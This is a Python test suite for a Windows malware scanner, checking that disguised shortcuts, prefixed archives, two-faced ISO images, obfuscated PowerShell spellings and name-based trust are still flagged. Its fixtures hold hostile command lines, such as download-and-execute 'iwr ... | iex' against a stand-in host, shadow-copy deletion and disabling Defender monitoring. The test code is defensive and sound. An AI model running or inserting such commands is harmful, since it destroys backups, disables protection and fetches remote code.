# SPDX-License-Identifier: GPL-3.0-or-later
# Copyright (C) 2026 Riza Karlsen
"""Ways a file could be read as something harmless, found in the review of 1.1.0: a marker for one file type inside
another, a zip with bytes in front, a disk image that lists different files to Windows, command spellings the rules
did not know, and trust given on a name alone. Every fixture is harmless text or bytes built by the test; nothing is
run and every address is under the reserved .invalid name."""
import base64
import io
import json
import os
import struct
import tarfile
import unittest
import zipfile
from unittest import mock

from tests import _env
import engine as E
import syscheck as S
import elevate as V

MB = 1024 * 1024
BAD = 'vssadmin delete shadows /all /quiet\r\nSet-MpPreference -DisableRealtimeMonitoring $true\r\n'
PS = r'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe'
HOOK_CLASS = b'\xca\xfe\xba\xbe https://discord.com/api/webhooks/1/x accessToken getSession'


def write(path, data):
    with open(path, 'wb') as f:
        f.write(data if isinstance(data, bytes) else data.encode())
    return path


def scan(path):
    return list(E.scan_files([path], {'defender': False, 'online': False}))[0]


def why(r):
    return ' | '.join(t for _, t, _ in r['reasons'])


def script(text, name='a.ps1'):
    r = E.new_result(name)
    E.analyze_script_text(r, text.lower())
    return why(r)


def lnk_bytes(args, extra=b''):
    return b'L\x00\x00\x00\x01\x14\x02\x00' + b'\x00' * 68 + extra + PS.encode('utf-16-le') + b'\x00\x00' + args.encode('utf-16-le')


def zip_bytes(entries):
    b = io.BytesIO()
    with zipfile.ZipFile(b, 'w') as z:
        for n, d in entries:
            z.writestr(n, d)
    return b.getvalue()


# ---------------------------------------------------------------------------------------------- a tiny ISO builder
def _both(n):
    return struct.pack('<I', n) + struct.pack('>I', n)


def _rec(name, lba, size, is_dir=False, enc='latin1'):
    nm = name if isinstance(name, bytes) else name.encode(enc)
    body = bytes([0]) + _both(lba) + _both(size) + b'\x00' * 7 + bytes([2 if is_dir else 0, 0, 0]) + b'\x01\x00\x00\x01' \
        + bytes([len(nm)]) + nm
    if len(body) % 2 == 0:
        body += b'\x00'
    return bytes([len(body) + 1]) + body


def _dir(lba, parent, items, enc):
    d = _rec(b'\x00', lba, 2048, True) + _rec(b'\x01', parent, 2048, True)
    for name, elba, size, is_dir in items:
        d += _rec(name + ('' if is_dir else ';1'), elba, size, is_dir, enc)
    return d.ljust(2048, b'\x00')


def _descriptor(typ, root_lba, joliet=False):
    d = bytearray(2048)
    d[0] = typ
    d[1:6] = b'CD001'
    d[6] = 1
    if joliet:
        d[88:91] = b'%/E'
    d[156:156 + 34] = _rec(b'\x00', root_lba, 2048, True)
    return bytes(d)


def iso(plain, joliet=None, udf=False):
    """plain / joliet: {'path/name': bytes}. Returns the image bytes."""
    sectors = {16: _descriptor(1, 0)}       # root lba filled in below
    nxt = [20]

    def alloc(data=b''):
        lba = nxt[0]
        nxt[0] += max(1, (len(data) + 2047) // 2048)
        return lba
    extents = {}

    def tree(files, enc):
        dirs = {'': {}}
        for p, data in files.items():
            parts = p.split('/')
            for i in range(len(parts) - 1):
                dirs.setdefault('/'.join(parts[:i + 1]), {})
            if data not in extents:
                extents[data] = alloc(data)
        lbas = {d: alloc() for d in dirs}
        for d in dirs:
            items = []
            for sub in dirs:
                if sub and sub.rsplit('/', 1)[0] == d and '/' in sub or (d == '' and sub and '/' not in sub):
                    if (sub.rsplit('/', 1)[0] if '/' in sub else '') == d:
                        items.append((sub.rsplit('/', 1)[-1], lbas[sub], 2048, True))
            for p, data in files.items():
                if (p.rsplit('/', 1)[0] if '/' in p else '') == d:
                    items.append((p.rsplit('/', 1)[-1], extents[data], len(data), False))
            parent = lbas[d.rsplit('/', 1)[0] if '/' in d else ''] if d else lbas['']
            sectors[lbas[d]] = _dir(lbas[d], parent, items, enc)
        return lbas['']
    sectors[16] = _descriptor(1, tree(plain, 'latin1'))
    n = 17
    if joliet is not None:
        sectors[n] = _descriptor(2, tree(joliet, 'utf-16-be'), joliet=True)
        n += 1
    term = bytearray(2048)
    term[0], term[1:6] = 255, b'CD001'
    sectors[n] = bytes(term)
    if udf:
        for k, ident in enumerate((b'BEA01', b'NSR02', b'TEA01')):
            s = bytearray(2048)
            s[1:6] = ident
            sectors[n + 1 + k] = bytes(s)
    for data, lba in extents.items():
        sectors[lba] = data
    out = bytearray((nxt[0] + 1) * 2048)
    for lba, data in sectors.items():
        out[lba * 2048:lba * 2048 + len(data)] = data
    return bytes(out)


class FileType(unittest.TestCase):
    def setUp(self):
        self.d = _env.work_dir('bypass')

    def test_pdf_marker_inside_a_shortcut_does_not_make_it_a_pdf(self):
        args = '-w hidden -c "iwr https://example.invalid/a | iex"'
        plain = scan(write(os.path.join(self.d, 'plain.lnk'), lnk_bytes(args)))
        marked = scan(write(os.path.join(self.d, 'marked.lnk'), lnk_bytes(args, extra=b'/c rem %PDF-1.7 &   ')))
        self.assertEqual(marked['kind'], 'lnk')
        self.assertGreaterEqual(marked['score'], plain['score'])
        self.assertGreaterEqual(plain['score'], 45)

    def test_file_named_lnk_that_starts_like_a_pdf_is_still_read_as_a_shortcut(self):
        r = scan(write(os.path.join(self.d, 'invoice.lnk'), b'%PDF-1.7\n' + lnk_bytes('-w hidden -c "iwr https://example.invalid/a | iex"')))
        self.assertIn('dressed up', why(r))
        self.assertIn('shortcut that runs a command line', why(r))

    def test_tar_whose_first_entry_is_named_like_a_pdf_marker_is_still_opened(self):
        b = io.BytesIO()
        with tarfile.open(fileobj=b, mode='w', format=tarfile.USTAR_FORMAT) as t:
            for name, data in (('%PDF-.txt', b'x'), ('run.bat', BAD.encode())):
                ti = tarfile.TarInfo(name)
                ti.size = len(data)
                t.addfile(ti, io.BytesIO(data))
        r = scan(write(os.path.join(self.d, 'docs.tar'), b.getvalue()))
        self.assertEqual(r['kind'], 'tar')
        self.assertIn('run.bat', why(r))

    def test_zip_and_jar_with_bytes_in_front_are_opened(self):
        jar = zip_bytes([('a/Main.class', HOOK_CLASS)])
        plain = scan(write(os.path.join(self.d, 'mod.jar'), jar))
        self.assertGreaterEqual(plain['score'], 20)
        for name, head in (('stub.jar', b'#!/bin/sh\nexec java -jar "$0" "$@"\n'), ('junk.jar', b'\x00' * 300), ('pdf.jar', b'%PDF-1.4\n')):
            r = scan(write(os.path.join(self.d, name), head + jar))
            self.assertGreaterEqual(r['score'], plain['score'], name)
        z = zip_bytes([('run.bat', BAD)])
        r = scan(write(os.path.join(self.d, 'files.zip'), b'junk in front ' * 20 + z))
        self.assertIn('run.bat', why(r))

    def test_zip_named_file_that_is_no_archive_is_not_reported_clean(self):
        r = scan(write(os.path.join(self.d, 'empty.zip'), b'this is not an archive at all\n' * 50))
        self.assertTrue(r.get('incomplete'))

    def test_four_chance_bytes_do_not_make_an_ordinary_file_an_archive(self):
        data = b'A' * 5000 + b'PK\x05\x06' + b'B' * 5000
        self.assertNotEqual(E.sniff(data, 'capture.bin'), 'zip')
        self.assertNotEqual(E.sniff(data, 'notes.txt'), 'zip')
        self.assertEqual(E.sniff(b'%PDF-1.4\n' + b'x' * 100, 'paper.pdf'), 'pdf')
        self.assertEqual(E.sniff(b'\n\n%PDF-1.4\n' + b'x' * 100, 'paper.pdf'), 'pdf')

    def test_script_padded_past_four_megabytes_is_read_to_the_end(self):
        plain = scan(write(os.path.join(self.d, 'plain.ps1'), BAD))
        padded = scan(write(os.path.join(self.d, 'padded.ps1'), b'#' + b'A' * (5 * MB) + b'\r\n' + BAD.encode()))
        self.assertGreaterEqual(padded['score'], plain['score'])
        self.assertFalse(padded.get('incomplete'))


class DiskImage(unittest.TestCase):
    def setUp(self):
        self.d = _env.work_dir('iso')
        self.lnk = lnk_bytes('-w hidden -c "iwr https://example.invalid/a | iex"')

    def test_ordinary_image_with_both_file_lists_is_read_once_and_complete(self):
        files = {'readme.txt': b'hello', 'docs/notes.txt': b'more notes'}
        r = scan(write(os.path.join(self.d, 'plain.iso'), iso(files, files)))
        self.assertEqual(r['kind'], 'iso')
        self.assertFalse(r.get('incomplete'), why(r))
        self.assertNotIn('different files', why(r))
        self.assertEqual(r['level'], 'low')

    def test_image_that_shows_windows_other_files_is_caught(self):
        r = scan(write(os.path.join(self.d, 'two-faced.iso'),
                       iso({'README.TXT': b'nothing to see'}, {'invoice.pdf.lnk': self.lnk, 'run.bat': BAD.encode()})))
        self.assertIn('different files', why(r))
        self.assertIn('invoice.pdf.lnk', why(r))
        self.assertNotEqual(r['level'], 'low')

    def test_file_three_folders_down_is_opened(self):
        files = {'a/b/c/run.bat': BAD.encode(), 'readme.txt': b'hi'}
        r = scan(write(os.path.join(self.d, 'deep.iso'), iso(files, files)))
        self.assertIn('run.bat', why(r))

    def test_udf_file_list_is_said_to_be_unread(self):
        files = {'readme.txt': b'hello'}
        self.assertTrue(scan(write(os.path.join(self.d, 'bridge.iso'), iso(files, files, udf=True))).get('incomplete'))
        only = bytearray(40 * 2048)
        only[16 * 2048 + 1:16 * 2048 + 6] = b'BEA01'
        only[17 * 2048 + 1:17 * 2048 + 6] = b'NSR03'
        self.assertTrue(scan(write(os.path.join(self.d, 'udf.iso'), bytes(only))).get('incomplete'))


class CommandSpelling(unittest.TestCase):
    RUNS_IT = 'downloads something from the internet and runs it'
    HIDDEN = 'runs hidden or encoded commands'
    WEAKENS = 'weakens Windows security settings'

    def test_carets_and_backticks_are_removed_before_the_rules_run(self):
        self.assertIn(self.RUNS_IT, script('po^wer^shell iwr http://example.invalid/a | i^ex', 'a.bat'))
        self.assertIn(self.RUNS_IT, script('i`wr http://example.invalid/a | i`e`x'))
        self.assertIn(self.RUNS_IT, script('cmd /c "pow""ershell irm http://example.invalid/a | iex"', 'a.bat'))
        self.assertNotIn(self.RUNS_IT, script('echo Tom ^& Jerry ^| sort', 'a.bat'))

    def test_every_spelling_of_an_encoded_or_hidden_command(self):
        b64 = base64.b64encode('Write-Host harmless fixture text'.encode('utf-16-le')).decode()
        self.assertGreaterEqual(len(b64), 40)
        for arg in ('-e', '-ec', '-en', '-enc', '-enco', '-encodedc', '-EncodedCommand', '/enc', '\u2013enc', '\u2014e'):
            self.assertIn(self.HIDDEN, script(f'powershell {arg} {b64}'), arg)
        self.assertIn(self.HIDDEN, script(f'powershell -enc "{b64}"'))
        for arg in ('-w hidden', '-win h', '-windowstyle hid', '-wi hidden', '/w hidden', '-w 1', '-WindowStyle 1'):
            self.assertIn(self.HIDDEN, script(f'powershell -nop {arg} -file x.ps1'), arg)

    def test_everyday_switches_are_not_hidden_windows(self):
        for t in ('ping -w 1 example.invalid', 'curl -w "%{http_code}" https://example.org', 'gcc -Wall -e main prog.c',
                  'powershell -File build.ps1 -Environment production', 'tar -xf a.tar -C out', 'app.exe -w help'):
            self.assertNotIn(self.HIDDEN, script(t, 'a.bat'), t)

    def test_execution_policy_with_the_scope_only_in_a_comment(self):
        self.assertIn(self.WEAKENS, script('Set-ExecutionPolicy Bypass -Force #-Scope Process'))
        self.assertIn(self.WEAKENS, script('Set-ExecutionPolicy Unrestricted; echo -Scope Process'))
        self.assertNotIn(self.WEAKENS, script('Set-ExecutionPolicy Bypass -Scope Process -Force'))


class Trust(unittest.TestCase):
    def test_admin_scripts_take_no_folder_from_the_environment(self):
        stub = base64.b64decode(V.encoded_command("'x'")).decode('utf-16-le')
        self.assertTrue(stub.startswith('$env:PSModulePath="$PSHOME\\Modules";'), stub[:80])
        self.assertNotIn('$env:ProgramFiles', stub)

    def signed(self, name, original, signer='Microsoft Corporation'):
        r = E.new_result('C:\\Users\\me\\AppData\\Roaming\\x\\' + name)
        r['kind'], r['original_name'] = 'pe', original
        E.add(r, 45, E.SYSTEM_IMPOSTER + f' ({name}) but lives outside Windows', True)
        E.apply_signature(r, 'Valid', signer)
        return any(t.startswith(E.SYSTEM_IMPOSTER) for _, t, _ in r['reasons'])

    def test_microsoft_signed_program_under_another_system_name_stays_flagged(self):
        self.assertTrue(self.signed('svchost.exe', 'OneDriveUpdater.exe'))
        self.assertTrue(self.signed('svchost.exe', ''))
        self.assertTrue(self.signed('notepad.exe', 'NOTEPAD.EXE', signer='Some Other Company Ltd'))
        self.assertFalse(self.signed('notepad.exe', 'NOTEPAD.EXE'))
        self.assertFalse(self.signed('notepad.exe', 'NOTEPAD.EXE.MUI', signer='Microsoft Windows'))

    def test_remote_relationship(self):
        T = 'type="http://schemas.openxmlformats.org/officedocument/2006/relationships/attachedtemplate"'
        for rel in (f'<relationship id="r" {T} target="http://example.invalid/t.dotm" targetmode="external"/>',
                    f"<relationship id='r' {T.replace(chr(34), chr(39))} target='https://example.invalid/t.dotm' targetmode='external'/>",
                    f'<relationship id="r" {T} target = "http://example.invalid/t.dotm" targetmode = "external" />',
                    f'<relationship id="r" {T} target="&#104;ttps://example.invalid/t.dotm" targetmode="external"/>',
                    f'<relationship id="r" {T} target="\\\\198.51.100.9\\share\\t.dotm" targetmode="external"/>',
                    f'<relationship id="r" {T} target="file://198.51.100.9/share/t.dotm" targetmode="external"/>'):
            self.assertTrue(E.remote_relationship(rel), rel)
        for rel in (f'<relationship id="r" {T} target="file:///c:/templates/t.dotx" targetmode="external"/>',
                    f'<relationship id="r" {T} target="c:\\templates\\t.dotx" targetmode="external"/>',
                    '<relationship id="r" type="http://schemas.openxmlformats.org/officedocument/2006/relationships/hyperlink" '
                    'target="https://example.org/" targetmode="external"/>',
                    f'<relationship id="r" {T} target="styles.xml"/>'):
            self.assertFalse(E.remote_relationship(rel), rel)
        many = ''.join(f'<relationship id="r{i}" type="x/styles" target="s{i}.xml"/>' for i in range(3000))
        self.assertTrue(E.remote_relationship(many + f'<relationship id="z" {T} target="http://example.invalid/t" targetmode="external"/>'))

    def test_folder_allowed_by_the_user_never_hides_known_malware(self):
        folder = {'kind': 'folder', 'path': r'C:\Users\me\Tools'}

        def result(known):
            r = E.new_result(r'C:\Users\me\Tools\x.exe')
            r.update(level='critical' if known else 'medium', verdict='x', known_malware=known, sha256='a' * 64)
            return r
        with mock.patch.object(E, 'allow_items', return_value=[folder]):
            r = result(True)
            E.apply_allow(r)
            self.assertEqual(r['level'], 'critical')
            self.assertFalse(r.get('allowed'))
            r = result(False)
            E.apply_allow(r)
            self.assertEqual(r['level'], 'clean')
        with mock.patch.object(E, 'allow_items', return_value=[{'kind': 'file', 'path': r'C:\Users\me\Tools\x.exe', 'sha256': 'a' * 64}]):
            r = result(True)
            E.apply_allow(r)
            self.assertEqual(r['level'], 'clean')         # the exact file, allowed by its content: the user's call

    def test_folders_made_at_the_root_of_the_windows_drive_count_as_user_writable(self):
        drive = (os.environ.get('SystemDrive') or 'C:')[:2]
        for p in (drive + r'\Games\x.exe', drive + r'\Intel\svch0st.exe', drive + r'\x\y\z.dll', r'E:\tools\a.exe'):
            self.assertTrue(E.user_writable(p), p)
        for p in (drive + r'\Windows\System32\cmd.exe', drive + r'\Program Files\App\a.exe', drive + r'\Program Files (x86)\App\a.exe',
                  drive + r'\Windows\Temp2\a.exe'):
            self.assertFalse(E.user_writable(p), p)

    def test_well_known_extension_id_is_trusted_only_from_the_store(self):
        d = _env.work_dir('ext2')
        local = os.path.join(d, 'Local')
        prof = os.path.join(local, 'Google', 'Chrome', 'User Data', 'Default')
        os.makedirs(prof)
        good = next(k for k, v in S.GOOD_EXT.items() if v == 'uBlock Origin')
        man = {'name': 'Totally Fine', 'version': '1.0', 'permissions': ['tabs', 'cookies', 'webRequest', '<all_urls>']}

        def run(location, update_url=None):
            m = dict(man, **({'update_url': update_url} if update_url else {}))
            write(os.path.join(prof, 'Preferences'), json.dumps({'extensions': {'settings': {good: {'location': location, 'manifest': m}}}}))
            with mock.patch.object(S, 'LOCAL', local), mock.patch.object(S, 'APPDATA', os.path.join(d, 'Roaming')):
                out = S.audit_extensions()
            self.assertEqual(len(out), 1, out)
            return out[0]
        store = run(1, 'https://clients2.google.com/service/update2/crx')
        self.assertIn('uBlock Origin', store['title'])
        self.assertEqual(store['level'], 'low')
        for loaded in (run(4), run(1, 'https://example.invalid/updates.xml')):
            self.assertNotIn('uBlock Origin', loaded['title'])
            self.assertIn('uses the ID of a well-known extension', loaded['detail'])
            self.assertNotEqual(loaded['level'], 'low')


if __name__ == '__main__':
    unittest.main()
